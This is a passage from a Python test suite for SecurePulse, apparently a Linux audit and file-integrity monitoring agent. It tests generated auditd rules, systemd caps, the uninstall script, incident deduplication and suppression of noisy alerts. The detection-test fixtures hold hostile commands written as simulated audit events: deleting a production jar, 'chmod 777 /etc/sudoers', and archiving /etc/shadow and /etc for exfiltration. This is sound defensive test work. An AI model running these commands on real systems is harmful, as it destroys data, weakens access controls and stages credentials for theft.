        self.assertNotIn("{rules_snippet}", script)

        # Verify /setup_node.sh shares the exact guarded snippet
        shared_snippet = app_module._build_securepulse_audit_rules_snippet()
        for tok in ("-b 8192", "-f 0", "-r 200", "-i", "discover_busy_bins", "add_user_dir_watch"):
            self.assertIn(tok, shared_snippet)

        # Optional bash -n + simulated execution check when a functional bash binary is available
        import glob
        import re as _re
        import subprocess
        import tempfile
        bash_bin = self._find_functional_bash()

        if bash_bin:
            with tempfile.NamedTemporaryFile("w", suffix=".sh", delete=False, encoding="utf-8") as tf:
                tf.write(script)
                tf_path = tf.name
            try:
                res = subprocess.run([bash_bin, "-n", tf_path], capture_output=True, text=True, timeout=10)
                self.assertEqual(res.returncode, 0, f"bash -n syntax error in /update_audit_rules.sh: {res.stderr} {res.stdout}")
            finally:
                os.unlink(tf_path)

            def _make_mock_bin(fake_bin_dir, posix_root):
                mock_scripts = {
                    "augenrules": "#!/usr/bin/env bash\necho '/usr/sbin/augenrules: No change'\nexit 0\n",
                    "auditctl": f"""#!/usr/bin/env bash
if [ "$1" = "--help" ]; then
    echo "usage: auditctl [options]"
    exit 0
fi
if [ "$1" = "--backlog_wait_time" ]; then
    exit 0
fi
if [ "$1" = "-c" ] && [ "$2" = "-R" ]; then
    cat "$3" >> "{posix_root}/loaded.rules"
    exit 0
fi
if [ "$1" = "-R" ]; then
    cat "$2" >> "{posix_root}/loaded.rules"
    exit 0
fi
if [ "$1" = "-l" ]; then
    if [ -f "{posix_root}/loaded.rules" ]; then
        cat "{posix_root}/loaded.rules"
    else
        echo "No rules"
    fi
    exit 0
fi
if [ "$1" = "-s" ]; then
    echo "enabled 1"
    echo "rate_limit 200"
    echo "backlog_limit 8192"
    echo "backlog_wait_time 0"
    exit 0
fi
exit 0
""",
                    "systemctl": "#!/usr/bin/env bash\nexit 0\n",
                    "pkill": "#!/usr/bin/env bash\nexit 0\n",
                }
                for name, body in mock_scripts.items():
                    p = os.path.join(fake_bin_dir, name)
                    with open(p, "w", encoding="utf-8", newline="\n") as fh:
                        fh.write(body)
                    os.chmod(p, 0o755)

            # Case 1: Host missing /root/.ssh, /etc/netplan, /etc/apparmor, /application, /data, /home
            with tempfile.TemporaryDirectory() as td:
                posix_td = _re.sub(r'^([A-Za-z]):/', lambda m: f"/{m.group(1).lower()}/", td.replace("\\", "/"))
                rules_d = os.path.join(td, "rules.d")
                fake_bin = os.path.join(td, "bin")
                etc_dir = os.path.join(td, "etc")
                os.makedirs(rules_d, exist_ok=True)
                os.makedirs(fake_bin, exist_ok=True)
                os.makedirs(etc_dir, exist_ok=True)
                for fn in ("passwd", "shadow", "group", "hosts", "hostname", "localtime"):
                    with open(os.path.join(etc_dir, fn), "w", encoding="utf-8") as fh:
                        fh.write("x\n")
                _make_mock_bin(fake_bin, posix_td)

                snippet_missing = (
                    shared_snippet
                    .replace("/etc/audit/rules.d/", f"{posix_td}/rules.d/")
                    .replace("/etc/audit/audit.rules", f"{posix_td}/audit.rules")
                    .replace("/etc/", f"{posix_td}/etc/")
                    .replace("/root/", f"{posix_td}/root_missing/")
                    .replace("/var/", f"{posix_td}/var_missing/")
                    .replace("/application", f"{posix_td}/app_missing")
                    .replace("/data", f"{posix_td}/data_missing")
                    .replace("/home", f"{posix_td}/home_missing")
                )
                sim_path = os.path.join(td, "sim.sh")
                with open(sim_path, "w", encoding="utf-8", newline="\n") as fh:
                    fh.write(f"#!/usr/bin/env bash\nset -e\nexport PATH=\"{posix_td}/bin:$PATH\"\n{snippet_missing}\n")
                sim_res = subprocess.run([bash_bin, sim_path], capture_output=True, text=True, timeout=20)
                self.assertEqual(sim_res.returncode, 0, f"Simulated host run failed:\nSTDOUT:\n{sim_res.stdout}\nSTDERR:\n{sim_res.stderr}")

                base_rules_path = os.path.join(rules_d, "10-securepulse-base.rules")
                gen_rules_path = os.path.join(rules_d, "50-securepulse.rules")
                self.assertTrue(os.path.exists(base_rules_path))
                self.assertTrue(os.path.exists(gen_rules_path))
                self.assertFalse(os.path.exists(os.path.join(rules_d, "securepulse.rules")))

                with open(base_rules_path, "r", encoding="utf-8") as fh:
                    base_content = fh.read()
                with open(gen_rules_path, "r", encoding="utf-8") as fh:
                    gen_rules = fh.read()

                for directive in ("-D", "-b 8192", "-f 0", "-r 200", "-i", "--backlog_wait_time 0"):
                    self.assertIn(directive, base_content.splitlines())
                self.assertNotIn("-D", [ln.strip() for ln in gen_rules.splitlines()])
                self.assertIn("Skipping missing audit watch path:", sim_res.stdout)
                self.assertNotIn("authorized_keys -p wa", gen_rules)
                self.assertNotIn("netplan", gen_rules)
                self.assertNotIn("app_mod", gen_rules)
                self.assertNotIn("data_mod", gen_rules)
                self.assertNotIn("home_mod", gen_rules)
                self.assertNotIn("-F dir=", gen_rules)
                self.assertIn("-k process_kill", gen_rules)
                self.assertTrue(os.path.exists(os.path.join(td, "loaded.rules")))
                self.assertEqual(glob.glob(os.path.join(td, "var_missing", "backups", "securepulse-audit-*")), [])

            # Case 2: Host WITH /application, /data, /home, busy binaries (java/postgres), and existing 99-cis.rules
            with tempfile.TemporaryDirectory() as td:
                posix_td = _re.sub(r'^([A-Za-z]):/', lambda m: f"/{m.group(1).lower()}/", td.replace("\\", "/"))
                rules_d = os.path.join(td, "rules.d")
                fake_bin = os.path.join(td, "bin")
                etc_dir = os.path.join(td, "etc")
                app_dir = os.path.join(td, "app_dir")
                data_dir = os.path.join(td, "data_dir")
                home_dir = os.path.join(td, "home_dir")
                for d in (rules_d, fake_bin, etc_dir, app_dir, data_dir, home_dir):
                    os.makedirs(d, exist_ok=True)
                for fn in ("passwd", "shadow", "group", "hosts", "hostname", "localtime"):
                    with open(os.path.join(etc_dir, fn), "w", encoding="utf-8") as fh:
                        fh.write("x\n")
                _make_mock_bin(fake_bin, posix_td)
                for busy_name in ("java", "postgres", "node", "redis-server"):
                    bp = os.path.join(fake_bin, busy_name)
                    with open(bp, "w", encoding="utf-8", newline="\n") as fh:
                        fh.write("#!/usr/bin/env bash\nexit 0\n")
                    os.chmod(bp, 0o755)
                for noisy_exec in ("tar", "zip", "base64", "curl", "xauth", "pulseaudio"):
                    np_bin = os.path.join(fake_bin, noisy_exec)
                    with open(np_bin, "w", encoding="utf-8", newline="\n") as fh:
                        fh.write("#!/usr/bin/env bash\nexit 0\n")
                    os.chmod(np_bin, 0o755)
                # Pre-existing hardening rule + legacy monolithic securepulse.rules
                with open(os.path.join(rules_d, "99-cis.rules"), "w", encoding="utf-8") as fh:
                    fh.write("-w /etc/cis-sentinel -p wa -k cis_sentinel\n")
                with open(os.path.join(rules_d, "securepulse.rules"), "w", encoding="utf-8") as fh:
                    fh.write("-D\n-f 1\n")

                snippet_busy = (
                    shared_snippet
                    .replace("/etc/audit/rules.d/", f"{posix_td}/rules.d/")
                    .replace("/etc/audit/audit.rules", f"{posix_td}/audit.rules")
                    .replace("/etc/", f"{posix_td}/etc/")
                    .replace("/root/", f"{posix_td}/root_missing/")
                    .replace("/var/", f"{posix_td}/var_dir/")
                    .replace("/application", f"{posix_td}/app_dir")
                    .replace("/data", f"{posix_td}/data_dir")
                    .replace("/home", f"{posix_td}/home_dir")
                )
                sim_path = os.path.join(td, "sim_busy.sh")
                with open(sim_path, "w", encoding="utf-8", newline="\n") as fh:
                    fh.write(f"#!/usr/bin/env bash\nset -e\nexport PATH=\"{posix_td}/bin:$PATH\"\n{snippet_busy}\n")
                sim_res = subprocess.run([bash_bin, sim_path], capture_output=True, text=True, timeout=20)
                self.assertEqual(sim_res.returncode, 0, f"Busy host simulation failed:\nSTDOUT:\n{sim_res.stdout}\nSTDERR:\n{sim_res.stderr}")

                # Existing 99-cis.rules must be backed up, legacy securepulse.rules removed without backup
                backup_dirs = glob.glob(os.path.join(td, "var_dir", "backups", "securepulse-audit-*"))
                self.assertEqual(len(backup_dirs), 1)
                self.assertTrue(os.path.exists(os.path.join(backup_dirs[0], "99-cis.rules")))
                self.assertFalse(os.path.exists(os.path.join(backup_dirs[0], "securepulse.rules")))
                self.assertFalse(os.path.exists(os.path.join(rules_d, "securepulse.rules")))
                self.assertFalse(os.path.exists(os.path.join(rules_d, "99-cis.rules")))

                with open(os.path.join(rules_d, "50-securepulse.rules"), "r", encoding="utf-8") as fh:
                    busy_rules = fh.read()

                # Busy runtime/DB & home-desktop never-rules exist and precede auid>=1000 dir watches
                self.assertIn("/bin/java -F dir=", busy_rules)
                self.assertIn("/bin/postgres -F dir=", busy_rules)
                self.assertIn("/bin/node -F dir=", busy_rules)
                self.assertIn("/bin/redis-server -F dir=", busy_rules)
                self.assertIn("/bin/xauth -F dir=", busy_rules)
                self.assertIn("/bin/pulseaudio -F dir=", busy_rules)
                self.assertNotIn("(deleted)", busy_rules)
                self.assertIn("-F auid>=1000 -F auid!=-1 -k app_mod", busy_rules)
                self.assertIn("-F auid>=1000 -F auid!=-1 -k data_mod", busy_rules)
                self.assertIn("-F auid>=1000 -F auid!=-1 -k home_mod", busy_rules)
                self.assertNotIn("-w /", "\n".join(ln for ln in busy_rules.splitlines() if "app_mod" in ln or "data_mod" in ln or "home_mod" in ln))

                first_never_idx = busy_rules.index("-a never,exit -F arch=b64 -F exe=")
                xauth_never_idx = busy_rules.index("/bin/xauth -F dir=")
                app_watch_idx = busy_rules.index("-k app_mod")
                data_watch_idx = busy_rules.index("-k data_mod")
                home_watch_idx = busy_rules.index("-k home_mod")
                self.assertLess(first_never_idx, app_watch_idx)
                self.assertLess(first_never_idx, data_watch_idx)
                self.assertLess(xauth_never_idx, home_watch_idx)

                # Re-run must be idempotent and NOT create an extra empty backup dir
                sim_res2 = subprocess.run([bash_bin, sim_path], capture_output=True, text=True, timeout=20)
                self.assertEqual(sim_res2.returncode, 0)
                backup_dirs_after = glob.glob(os.path.join(td, "var_dir", "backups", "securepulse-audit-*"))
                self.assertEqual(len(backup_dirs_after), 1)

    def test_service_resource_limits_and_uninstall_script(self):
        """
        Verify resource caps across securepulse systemd definitions (without setting
        MemoryMax on auditd) and confirm /uninstall_agent.sh safely cleans up without auditctl -D.
        """
        class MockRequest:
            method = "GET"
            base_url = "https://soc.bsmartone.com:3443/"
            query_params = {}
            headers = {}

        # 1. Verify /setup_node.sh agent unit caps
        coro = app_module.setup_script(MockRequest())
        try:
            coro.send(None)
            setup_resp = None
        except StopIteration as e:
            setup_resp = e.value
        setup_text = setup_resp.body.decode("utf-8")

        repo_root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        with open(os.path.join(repo_root, "install.sh"), "r", encoding="utf-8") as fh:
            install_text = fh.read()
        with open(os.path.join(repo_root, "securepulse-agent.service"), "r", encoding="utf-8") as fh:
            service_text = fh.read()

        required_caps = (
            "Nice=10",
            "IOSchedulingClass=idle",
            "CPUAccounting=yes",
            "CPUQuota=10%",
            "MemoryAccounting=yes",
            "MemoryHigh=infinity",
            "MemoryMax=256M",
            "MemorySwapMax=0",
            "TasksMax=50",
        )
        for label, content in (
            ("/setup_node.sh", setup_text),
            ("install.sh", install_text),
            ("securepulse-agent.service", service_text),
        ):
            for cap in required_caps:
                self.assertIn(cap, content, f"{label} missing resource limit directive: {cap}")

        # 2. Verify auditd drop-in cap configuration (must NOT set MemoryMax on auditd)
        snippet = app_module._build_securepulse_audit_rules_snippet()
        auditd_marker = "/etc/systemd/system/auditd.service.d/securepulse-limits.conf\n"
        self.assertIn(auditd_marker, snippet)
        auditd_cap_block = snippet.split(auditd_marker, 1)[1].split("\nAUDITD_CAP_EOF", 1)[0]
        self.assertIn("CPUAccounting=yes", auditd_cap_block)
        self.assertIn("CPUQuota=10%", auditd_cap_block)
        self.assertIn("Nice=5", auditd_cap_block)
        self.assertNotIn("MemoryMax", auditd_cap_block, "Must NEVER set MemoryMax on auditd daemon")
        self.assertNotIn("MemorySwapMax", auditd_cap_block, "Must NEVER set MemorySwapMax on auditd daemon")
        self.assertIn("systemctl set-property auditd CPUQuota=10% Nice=5", snippet)
        self.assertIn("SP_CAP_EOF", snippet)
        sp_cap_block = snippet.split("SP_CAP_EOF", 2)[1]
        self.assertIn("MemoryHigh=infinity", sp_cap_block)
        self.assertIn("MemorySwapMax=0", sp_cap_block)
        self.assertIn("CPUQuota=10% MemoryAccounting=yes MemoryHigh=infinity MemoryMax=256M TasksMax=50", snippet)
        self.assertIn('systemctl set-property "$sp_unit" MemorySwapMax=0', snippet)
        self.assertIn("for sp_unit in securepulse securepulse-agent; do", snippet)

        # 3. Verify /uninstall_agent.sh removes only SecurePulse files and never calls bare auditctl -D
        coro_un = app_module.uninstall_agent_script(MockRequest())
        try:
            coro_un.send(None)
            un_resp = None
        except StopIteration as e:
            un_resp = e.value
        self.assertEqual(un_resp.status_code, 200)
        self.assertEqual(un_resp.media_type, "text/x-shellscript")
        un_script = un_resp.body.decode("utf-8")

        exec_lines = "\n".join(
            ln for ln in un_script.splitlines() if not ln.lstrip().startswith("#")
        )
        self.assertNotIn("auditctl -D", exec_lines, "Uninstall script must NOT run bare auditctl -D")
        for expected in (
            "/etc/audit/rules.d/10-securepulse-base.rules",
            "/etc/audit/rules.d/50-securepulse.rules",
            "/etc/audit/rules.d/securepulse.rules",
            "/var/backups/securepulse-audit-*",
            "augenrules --load",
            "/etc/systemd/system/securepulse.service.d",
            "/etc/systemd/system/securepulse-agent.service.d",
            "/etc/systemd/system/auditd.service.d",
            "systemctl daemon-reload",
        ):
            self.assertIn(expected, un_script)

        bash_bin = self._find_functional_bash()
        if bash_bin:
            import subprocess
            import tempfile
            with tempfile.NamedTemporaryFile("w", suffix=".sh", delete=False, encoding="utf-8") as tf:
                tf.write(un_script)
                tf_path = tf.name
            try:
                res = subprocess.run([bash_bin, "-n", tf_path], capture_output=True, text=True, timeout=10)
                self.assertEqual(res.returncode, 0, f"bash -n syntax error in /uninstall_agent.sh: {res.stderr} {res.stdout}")
            finally:
                os.unlink(tf_path)

    def test_incident_dedup_update_and_postgres_percent_safety(self):
        """
        Verify db.log_alert() updates existing open incidents cleanly (both when
        evidence_data changes and when upgrading weak 'root' attribution) without
        unescaped '%' SQL literals, and verify DictRowWrapper rejects unescaped '%'.
        """
        old_ts = "2026-12-15 10:56:12"
        with db.get_db_connection() as conn:
            with conn.cursor() as cur:
                # 1. Confirm DictRowWrapper catches unescaped '%' in parameterized SQL just like psycopg2
                with self.assertRaises(ValueError):
                    cur.execute("SELECT * FROM servers WHERE name ILIKE '%unverified%' AND id = %s;", (14,))

                # 2. Seed an existing open incident from the previous day (#7945 pattern)
                cur.execute(
                    """
                    INSERT INTO incidents (
                        id, title, severity, description, status, assigned_to,
                        server_id, dedup_key, occurrences, evidence_data,
                        first_seen, last_seen, created_at, updated_at
                    ) VALUES (
                        7945, 'Perm Mod Alert — root', 'warning',
                        'Detection Rule [Kernel Audit]: perm_mod event triggered by user ''root'' (AUID: 0) using ''less'' (/usr/bin/less) on file ''(null)''.',
                        'open', 'Unassigned', 14, '14:AUDIT_PERM_MOD', 1, %s,
                        %s, %s, %s, %s
                    );
                    """,
                    (json.dumps({"private_ip": "10.0.0.11", "public_ip": "13.235.141.208"}), old_ts, old_ts, old_ts, old_ts),
                )

        # Trigger duplicate AUDIT_PERM_MOD with new human actor & updated public_ip (ev_changed=True)
        db.log_alert(
            14,
            "AUDIT_PERM_MOD",
            "Detection Rule [Kernel Audit]: perm_mod event triggered by user 'mannan' (AUID: 1002) using 'chmod' (/usr/bin/chmod) on file 'test.sh'.",
            severity="warning",
            title="Perm Mod Alert by mannan",
            evidence_data={"public_ip": "13.235.141.209", "login_user": "mannan", "target_path": "test.sh"},
        )
        # Trigger a third occurrence without changing IP (ev_changed=False)
        db.log_alert(
            14,
            "AUDIT_PERM_MOD",
            "Detection Rule [Kernel Audit]: perm_mod event triggered by user 'mannan' (AUID: 1002) using 'chmod' (/usr/bin/chmod) on file 'test2.sh'.",
            severity="warning",
            title="Perm Mod Alert by mannan",
            evidence_data={"public_ip": "13.235.141.209", "login_user": "mannan", "target_path": "test2.sh"},
        )

        incs = self._fetch_open_incidents(14)
        self.assertEqual(len(incs), 1)
        inc = incs[0]
        self.assertEqual(inc["occurrences"], 3, f"Expected occurrences=3 after dedup updates, got {inc}")
        self.assertNotEqual(str(inc["updated_at"]), old_ts)
        self.assertEqual(inc["title"], "Perm Mod Alert by mannan")
        self.assertIn("user 'mannan'", inc["description"])
        ev_loaded = json.loads(inc["evidence_data"]) if isinstance(inc["evidence_data"], str) else inc["evidence_data"]
        self.assertEqual(ev_loaded.get("public_ip"), "13.235.141.209")

    def test_get_server_incidents_filtered_preserves_alerts_beyond_80_chars_and_log_endpoints(self):
        """
        Verify get_server_incidents_filtered() does not drop alerts sharing an identical
        80-char prefix with an existing incident, sorts open rows ahead of closed rows,
        and audit-health / log endpoints work cleanly with db.is_postgres() and parameterized LIKE.
        """
        old_ts = "2026-12-15 10:56:12"
        new_ts = "2026-12-16 12:52:47"
        prefix = "Detection Rule [Kernel Audit]: perm_mod event triggered by user 'mannan' (AUID: 1002) "
        self.assertGreaterEqual(len(prefix), 80)

        with db.get_db_connection() as conn:
            with conn.cursor() as cur:
                cur.execute(
                    """
                    INSERT INTO incidents (
                        id, title, severity, description, status, assigned_to,
                        server_id, dedup_key, occurrences, first_seen, last_seen, created_at, updated_at
                    ) VALUES
                    (8001, 'Perm Mod Alert by mannan', 'warning', %s, 'open', 'Unassigned', 14, '14:AUDIT_PERM_MOD', 1, %s, %s, %s, %s),
                    (8002, 'Service Stopped — Old', 'warning', 'Old closed alert', 'closed', 'Unassigned', 14, '14:service_stopped', 1, %s, %s, %s, %s);
                    """,
                    (
                        prefix + "using 'less' (/usr/bin/less) on file '(null)'.", old_ts, old_ts, old_ts, old_ts,
                        new_ts, new_ts, new_ts, new_ts,
                    ),
                )
                # Raw alert 1: identical description to incident 8001 -> must still deduplicate
                cur.execute(
                    "INSERT INTO alerts (server_id, alert_type, severity, title, message, is_resolved, created_at) VALUES (14, 'AUDIT_PERM_MOD', 'warning', 'Perm Mod Alert by mannan', %s, 0, %s);",
                    (prefix + "using 'less' (/usr/bin/less) on file '(null)'.", old_ts),
                )
                # Raw alert 2: identical first 80+ chars but different command/file -> must NOT be dropped
                cur.execute(
                    "INSERT INTO alerts (server_id, alert_type, severity, title, message, is_resolved, created_at) VALUES (14, 'AUDIT_PERM_MOD', 'warning', 'Perm Mod Alert by mannan', %s, 0, %s);",
                    (prefix + "using 'chmod' (/usr/bin/chmod) on file 'test.sh'.", new_ts),
                )
                cur.execute(
                    "INSERT INTO pushed_logs (server_id, source, log_type, log_level, message) VALUES (14, '/var/log/auth.log', 'os', 'INFO', 'chmod +x /tmp/test.sh');"
                )

        items = db.get_server_incidents_filtered(14, status="all", severity="warning", days=30, limit=500)
        descs = [it.get("description") or "" for it in items]
        self.assertEqual(len(items), 3, f"Expected 2 open rows (inc + distinct chmod raw alert) + 1 closed row, got: {items}")
        self.assertTrue(any("chmod" in d and "test.sh" in d for d in descs))
        self.assertEqual(items[-1]["status"], "closed")

        health = db.get_server_audit_health(14)
        self.assertEqual(health["unverified_attributions"], 0)

        class _FakeReq:
            def __init__(self, qp=None):
                self.session = {"user_id": 1, "role": "admin", "user_role": "admin"}
                self.query_params = qp or {}

            async def json(self):
                return {}

        alerts_res = app_module.api_get_alerts(request=_FakeReq(), server_id=14, log_type="postgres")
        self.assertIn("items", alerts_res)

        for lt in ("os", "tomcat", "postgres", "soar", "userdel"):
            coro = app_module.api_log_streams(_FakeReq({"server_id": "14", "log_type": lt}))
            try:
                coro.send(None)
                rows = []
            except StopIteration as exc:
                rows = exc.value
            self.assertIsInstance(rows, list)
            if lt == "os":
                self.assertEqual(len(rows), 1)

        coro_files = app_module.api_server_log_files(14)
        try:
            coro_files.send(None)
            files_res = {}
        except StopIteration as exc:
            files_res = exc.value
        self.assertEqual(len(files_res.get("files") or []), 1)
        self.assertEqual(files_res["files"][0]["source"], "/var/log/auth.log")

    def test_os_desktop_lifecycle_noise_suppressed_while_genuine_threats_alert(self):
        """
        Ensure OS/systemd/X11/desktop lifecycle events never generate false incidents
        (including #INC-8560 systemd --user SIGKILL -> null-sink and xauth .Xauthority),
        while genuine operator kills/deletes/chmod/mixed-batch tamper STILL fire, and verify
        historical backlog cleanup migration closes noisy incidents without touching genuine ones.
        """
        ts = time.time() - 2.0
        kill_java_hex = "kill\x00-9\x002222".encode("utf-8").hex()
        rm_app_hex = "rm\x00-rf\x00/application/app/prod.jar".encode("utf-8").hex()
        chmod_777_sudoers_hex = "chmod\x00777\x00/etc/sudoers".encode("utf-8").hex()

        with patch.object(app_module, "_is_rule_enabled", return_value=True):
            # Server 14: All OS/systemd/desktop noise (0 incidents expected)
            app_module._check_unified_fim(14, {
                "audit_events": [
                    {
                        # Exact #INC-8560 reproduction: systemd --user SIGKILL targeting null-sink
                        "serial": 9901, "epoch": ts, "key": "process_kill",
                        "auid": "1742601378", "username": "manoj.kn", "effective_user": "manoj.kn",
                        "comm": "systemd", "exe": "/usr/lib/systemd/systemd",
                        "line": (
                            f'type=SYSCALL msg=audit({ts:.3f}:9901): arch=c00000b7 syscall=62 success=yes exit=0 '
                            f'a0=89698 a1=9 auid=1742601378 uid=1742601378 gid=1742600513 euid=1742601378 '
                            f'comm="systemd" exe="/usr/lib/systemd/systemd" key="process_kill"\n'
                            f'type=OBJ_PID msg=audit({ts:.3f}:9901): opid=562936 oauid=1742601378 ouid=1742601378 '
                            f'oses=99 obj=unconfined ocomm="null-sink"'
                        ),
                    },
                    {
                        # xauth manipulating .Xauthority-c on SSH/RDP login
                        "serial": 9902, "epoch": ts + 0.1, "key": "home_mod",
                        "auid": "1742601378", "username": "manoj.kn",
                        "comm": "xauth", "exe": "/usr/bin/xauth", "path": "/home/manoj.kn/.Xauthority-c",
                        "line": f'type=SYSCALL msg=audit({ts+0.1:.3f}:9902): auid=1742601378 uid=1742601378 comm="xauth" exe="/usr/bin/xauth" name="/home/manoj.kn/.Xauthority-c" key="home_mod"',
                    },
                    {
                        # desktop pipewire unlinking runtime file under delete
                        "serial": 9903, "epoch": ts + 0.2, "key": "delete",
                        "auid": "1742601378", "username": "manoj.kn",
                        "comm": "pipewire", "exe": "/usr/bin/pipewire", "path": "/run/user/1000/pipewire-0",
                        "line": f'type=SYSCALL msg=audit({ts+0.2:.3f}:9903): auid=1742601378 comm="pipewire" exe="/usr/bin/pipewire" name="/run/user/1000/pipewire-0" key="delete"',
                    },
                    {
                        # chronyd NTP clock adjustment under time-change
                        "serial": 9904, "epoch": ts + 0.3, "key": "time-change",
                        "auid": "1002", "username": "mannan",
                        "comm": "chronyd", "exe": "/usr/sbin/chronyd",
                        "line": f'type=SYSCALL msg=audit({ts+0.3:.3f}:9904): auid=1002 comm="chronyd" exe="/usr/sbin/chronyd" key="time-change"',
                    },
                    {
                        # sudo fchmodat on /dev/pts/3 PTY device
                        "serial": 9905, "epoch": ts + 0.4, "key": "perm_mod",
                        "auid": "1002", "username": "mannan",
                        "comm": "sudo", "exe": "/usr/bin/sudo", "path": "/dev/pts/3",
                        "line": f'type=SYSCALL msg=audit({ts+0.4:.3f}:9905): auid=1002 comm="sudo" exe="/usr/bin/sudo" name="/dev/pts/3" key="perm_mod"',
                    },
                ],
                "file_changes": [
                    {"path": "/home/manoj.kn/.Xauthority-n", "type": "modified", "detail": "X11 cookie update"},
                    {"path": "/home/manoj.kn/.cache/dconf/user", "type": "modified", "detail": "desktop cache"},
                ],
            })
            self.assertEqual(len(self._fetch_open_incidents(14)), 0, f"Expected 0 OS/desktop false incidents on server 14, got {self._fetch_open_incidents(14)}")

            # Server 15: Mixed batch (real /home tamper followed by xauth noise) + real kill/delete/chmod 777 -> all 4 MUST fire
            app_module._check_unified_fim(15, {
                "audit_events": [
                    {
                        # Real user modification in /home followed by xauth noise in same batch
                        "serial": 9910, "epoch": ts, "key": "home_mod",
                        "auid": "1002", "username": "mannan",
                        "comm": "vi", "exe": "/usr/bin/vim.basic", "path": "/home/mannan/prod.sql",
                        "line": f'type=SYSCALL msg=audit({ts:.3f}:9910): auid=1002 comm="vi" exe="/usr/bin/vim.basic" name="/home/mannan/prod.sql" key="home_mod"',
                    },
                    {
                        "serial": 9911, "epoch": ts + 0.05, "key": "home_mod",
                        "auid": "1002", "username": "mannan",
                        "comm": "xauth", "exe": "/usr/bin/xauth", "path": "/home/mannan/.Xauthority-c",
                        "line": f'type=SYSCALL msg=audit({ts+0.05:.3f}:9911): auid=1002 comm="xauth" exe="/usr/bin/xauth" name="/home/mannan/.Xauthority-c" key="home_mod"',
                    },
                    {
                        # Genuine CLI kill -9 targeting java
                        "serial": 9912, "epoch": ts + 0.1, "key": "process_kill",
                        "auid": "1002", "username": "mannan",
                        "comm": "kill", "exe": "/usr/bin/kill",
                        "line": (
                            f'type=SYSCALL msg=audit({ts+0.1:.3f}:9912): syscall=62 auid=1002 comm="kill" exe="/usr/bin/kill" key="process_kill"\n'
                            f'type=EXECVE msg=audit({ts+0.1:.3f}:9912): argc=3 a0="kill" a1="-9" a2="2222"\n'
                            f'type=OBJ_PID msg=audit({ts+0.1:.3f}:9912): opid=2222 ocomm="java" proctitle={kill_java_hex}'
                        ),
                    },
                    {
                        # Genuine rm -rf inside /application
                        "serial": 9913, "epoch": ts + 0.2, "key": "delete",
                        "auid": "1002", "username": "mannan",
                        "comm": "rm", "exe": "/usr/bin/rm", "path": "/application/app/prod.jar",
                        "line": f'type=SYSCALL msg=audit({ts+0.2:.3f}:9913): syscall=263 auid=1002 comm="rm" exe="/usr/bin/rm" name="/application/app/prod.jar" key="delete" proctitle={rm_app_hex}',
                    },
                    {
                        # Genuine chmod 777 on /etc/sudoers
                        "serial": 9914, "epoch": ts + 0.3, "key": "scope",
                        "auid": "1002", "username": "mannan",
                        "comm": "chmod", "exe": "/usr/bin/chmod", "path": "/etc/sudoers",
                        "line": f'type=SYSCALL msg=audit({ts+0.3:.3f}:9914): syscall=268 auid=1002 comm="chmod" exe="/usr/bin/chmod" name="/etc/sudoers" key="scope" proctitle={chmod_777_sudoers_hex}',
                    },
                ],
                "file_changes": [],
            })

        incs_15 = self._fetch_open_incidents(15)
        self.assertEqual(len(incs_15), 4, f"Expected all 4 genuine incidents (home_mod, kill java, rm /application, chmod 777 sudoers), got {incs_15}")

        # Verify historical cleanup migration closes #INC-8560 + xauth noise while keeping genuine java kill OPEN
        with db.get_db_connection() as conn:
            with conn.cursor() as cur:
                cur.execute(
                    """
                    INSERT INTO incidents (id, title, severity, description, status, assigned_to, server_id, dedup_key, occurrences)
                    VALUES
                    (8560, 'Process Kill (kill -9 562995 -> null-sink) by manoj.kn', 'critical',
                     'Detection Rule [Kernel Audit]: process_kill event triggered by user ''manoj.kn'' (effective: ''manoj.kn'', AUID: 1742601378) executed ''kill -9 562995'' (/usr/lib/systemd/systemd) targeting null-sink PID 562936.',
                     'open', 'Unassigned', 14, '14:AUDIT_PROCESS_KILL', 1),
                    (8561, 'Home Mod Alert by manoj.kn', 'warning',
                     'Detection Rule [Kernel Audit]: home_mod event triggered by user ''manoj.kn'' using ''xauth'' (/usr/bin/xauth) on file ''/home/manoj.kn/.Xauthority-c''.',
                     'open', 'Unassigned', 14, '14:AUDIT_HOME_MOD', 1),
                    (8562, 'Process Kill (kill -9 2222 -> java) by mannan', 'critical',
                     'Detection Rule [Kernel Audit]: process_kill event triggered by user ''mannan'' (effective: ''mannan'', AUID: 1002) executed ''kill -9 2222'' (/usr/bin/kill) targeting java PID 2222.',
                     'open', 'Unassigned', 14, '14:AUDIT_PROCESS_KILL_JAVA', 1);
                    """
                )
        db.init_db()
        with db.get_db_connection() as conn:
            with conn.cursor() as cur:
                cur.execute("SELECT id, status FROM incidents WHERE id IN (8560, 8561, 8562) ORDER BY id;")
                statuses = {r["id"]: r["status"] for r in cur.fetchall()}
        self.assertEqual(statuses.get(8560), "closed")
        self.assertEqual(statuses.get(8561), "closed")
        self.assertEqual(statuses.get(8562), "open")

    def test_rate_limited_summary_tar_df_and_varlog_stream_filters(self):
        """
        Verify exact reproductions of #INC-9015 (agent rate_limited summary), dpkg `tar -df`,
        and non-interactive `tty=(none)` `/var/log`-only `tar -cf -` streams (#INC-6932/#INC-6931)
        produce 0 alerts, while interactive/sensitive `tar -c` still fires CRITICAL, and verify
        historical cleanup migration closes #9015/#6932/#6931 safely.
        """
        ts = time.time() - 2.0
        varlog_stream_hex = "tar\x00-cf\x00-\x00/var/log/syslog.4.gz\x00/var/log/kern.log.3.gz".encode("utf-8").hex()
        tar_df_hex = "tar\x00-df\x00alternatives.tar.0\x00-C\x00/var/lib/dpkg\x00alternatives".encode("utf-8").hex()
        tar_etc_cron_hex = "tar\x00-cf\x00-\x00/etc/shadow".encode("utf-8").hex()
        tar_exfil_hex = "tar\x00-czf\x00/tmp/exfil.tar.gz\x00/etc".encode("utf-8").hex()

        with patch.object(app_module, "_is_rule_enabled", return_value=True):
            # Server 14: phantom rate_limited marker + dpkg tar -df + non-interactive /var/log stream -> 0 incidents
            app_module._check_unified_fim(14, {
                "audit_events": [
                    {
                        # Exact #INC-9015 reproduction: agent 100/min rate-limit summary marker
                        "serial": 147608, "epoch": ts, "key": "archive_staging",
                        "rate_limited": True, "rate_count": 100, "auid": "0", "username": "root",
                        "line": "Key 'archive_staging' exceeded 100 events/min rate limit (Aggregated Summary)",
                    },
                    {
                        # Exact dpkg cron diff check
                        "serial": 147609, "epoch": ts + 0.1, "key": "archive_staging",
                        "auid": "4294967295", "username": "root", "comm": "tar", "exe": "/usr/bin/tar",
                        "line": f'type=SYSCALL msg=audit({ts+0.1:.3f}:147609): tty=(none) auid=4294967295 comm="tar" exe="/usr/bin/tar" key="archive_staging" proctitle={tar_df_hex}',
                    },
                    {
